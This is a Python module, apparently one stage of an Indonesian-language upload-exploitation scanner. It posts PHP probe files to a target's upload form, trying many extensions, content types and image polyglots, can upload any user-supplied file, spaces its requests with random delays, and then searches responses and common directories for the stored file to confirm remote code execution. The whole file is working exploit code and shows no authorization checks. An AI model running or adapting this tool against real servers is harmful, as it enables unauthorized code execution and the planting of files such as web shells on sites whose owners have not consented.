# stages/s7_payload.py
import re
import os
import time
import random
import string
from core.stage import BaseStage
from core.context import ScanContext
from core.http import record_status

class S7Payload(BaseStage):
    @property
    def name(self) -> str: return "Tahap 7 - Payload PHP"

    def can_run(self, ctx: ScanContext) -> bool:
        return not ctx.aborted and ctx.verdict == "GO"

    def run(self, ctx: ScanContext) -> None:
        print(f"  [{self.name}] Mengirim payload...")
        
        form = ctx.active_form
        action_url = form["action_url"]
        field_name = form["file_fields"][0]
        data_fields = form.get("data_fields", {})
        
        # Pindahkan ajax_headers ke atas biar bisa dipakai di file user
        ajax_headers = {"X-Requested-With": "XMLHttpRequest"}

        random_str = "".join(random.choices(string.ascii_lowercase + string.digits, k=6))
        marker_prefix = f"P-{random_str}-"

        # A-3: Pisahkan file user asli dan file probe
        if ctx.local_file_path and os.path.exists(ctx.local_file_path):
            user_filename = os.path.basename(ctx.local_file_path)
            with open(ctx.local_file_path, "rb") as f:
                user_content = f.read()
            
            print(f"      -> Mengunggah file kustom ASLI (Tanpa marker): {user_filename}")
            files_user = {field_name: (user_filename, user_content, "application/octet-stream")}
            try:
                res_user = ctx.client.post(action_url, files=files_user, data=data_fields, headers=ajax_headers)
                record_status(ctx, res_user.status_code)
                print(f"         [v] File kustom terkirim (Status: {res_user.status_code}).")
                # N-10: Simpan attempt dengan konteks lengkap
                ctx.attempts.append({
                    "kind": "user", "filename": user_filename, "posted_to": action_url, 
                    "url": "Lokasi file user tidak terverifikasi", 
                    "marker": "NONE", "status": res_user.status_code
                })
            except Exception as e:
                print(f"         [!] Error upload file user: {e}")

            # Siapkan probe untuk nentuin RCE
            payload_content = f'<?php echo "{marker_prefix}".(7*191)."-".php_uname("s")."-".get_current_user(); ?>'.encode('utf-8')
            filename = "probe"
            extensions = [".php", ".phtml", ".php5"] # Ekstensi minimal buat probe
            ctypes = ["application/octet-stream"]
        else:
            payload_content = f'<?php echo "{marker_prefix}".(7*191)."-".php_uname("s")."-".get_current_user(); ?>'.encode('utf-8')
            filename = "p"
            # C-5: Baca dari file txt
            try:
                with open("payloads/extensions.txt", "r") as f:
                    extensions = [line.strip() for line in f if line.strip()]
                with open("payloads/content_types.txt", "r") as f:
                    ctypes = [line.strip() for line in f if line.strip()]
            except FileNotFoundError:
                extensions = [".php", ".php5", ".phtml"]
                ctypes = ["application/octet-stream"]
        
        # C-3: Batasi maksimal 80 request (15 ekstensi x 5 ctype = 75)
        request_count = 0
        # C-5: Loop bersarang (Ekstensi x Content-Type)
        for ext in extensions:
            for ctype in ctypes:
                request_count += 1
                if request_count > 80:
                    print("      [!] Batas maksimal request tercapai. Berhenti.")
                    break
                final_filename = f"{filename}{ext}" if ext else filename
                
                # C-6: Jeda antar request
                time.sleep(random.uniform(0.5, 1.5)) 
                
                if final_filename.endswith(".jpg"):
                    from payloads.polyglot import create_polyglot
                    file_content = create_polyglot(payload_content.decode('utf-8', errors='ignore'), "jpeg")
                    mime_type = "image/jpeg"
                elif final_filename.endswith(".gif"):
                    from payloads.polyglot import create_polyglot
                    file_content = create_polyglot(payload_content.decode('utf-8', errors='ignore'), "gif")
                    mime_type = "image/gif"
                else:
                    file_content = payload_content
                    mime_type = ctype # Gunakan content-type dari file txt
                    
                files = {field_name: (final_filename, file_content, mime_type)}
                print(f"      -> Mengirim: {final_filename} ({mime_type})")
                
                try:
                    res = ctx.client.post(action_url, files=files, data=data_fields, headers=ajax_headers)
                    record_status(ctx, res.status_code)
                    
                    file_url = None
                    
                    # N-6: Pencarian presisi untuk file yang di-rename
                    if ctx.gates.get("G-B") and ctx.gates.get("stored_name"):
                        # Ambil ekstensi dari file yang baru saja kita kirim
                        final_ext = os.path.splitext(final_filename)[1]
                        
                        # Cari semua URL dengan ekstensi tersebut di response (Regex sudah dibenerin)
                        matches = re.findall(r"['\"]?([a-zA-Z0-9_\-/\.]*" + re.escape(final_ext) + r")['\"]?", res.text)
                        
                        # Filter buang nama file statis
                        static_files = ["index", "config", "db", "database", "footer", "header", "login", "logout"]
                        match = None
                        for m in matches:
                            if not any(sf in m.lower() for sf in static_files):
                                # Trik bikin dummy match object biar kodenya di bawah tetep jalan
                                class DummyMatch:
                                    def __init__(self, val): self.val = val
                                    def group(self, idx): return self.val
                                match = DummyMatch(m)
                                break
                    else:
                        match = re.search(r"['\"]?([a-zA-Z0-9_\-/\.]*" + re.escape(final_filename) + r")['\"]?", res.text)
                    
                    if match:
                        file_path = match.group(1)
                        if not file_path.startswith("/") and not file_path.startswith("http"):
                            file_path = "/" + file_path
                        file_url = str(ctx.target.base_url).rstrip("/") + file_path if not file_path.startswith("http") else file_path
                    else:
                        # Blind Probing
                        from urllib.parse import urlparse
                        parsed_action = urlparse(action_url)
                        action_dir = "/".join(parsed_action.path.split("/")[:-1]) + "/"
                        possible_dirs = [action_dir] + ["/uploads/", "/files/", "/doc/", "/media/", "/images/", "/assets/"]
                        
                        for d in possible_dirs:
                            test_url = str(ctx.target.base_url).rstrip("/") + d + final_filename
                            check = ctx.client.get(test_url)
                            if check.status_code == 200 and (marker_prefix in check.text or "FILE-KUSTOM" in check.text):
                                file_url = test_url
                                break

                    if file_url:
                        print(f"         [v] URL: {file_url}")
                        ctx.attempts.append({"kind": "probe", "filename": final_filename, "url": file_url, "marker": marker_prefix, "status": res.status_code})
                        return # Stop total kalau udah dapet
                except Exception as e:
                    print(f"         [!] Error upload: {e}")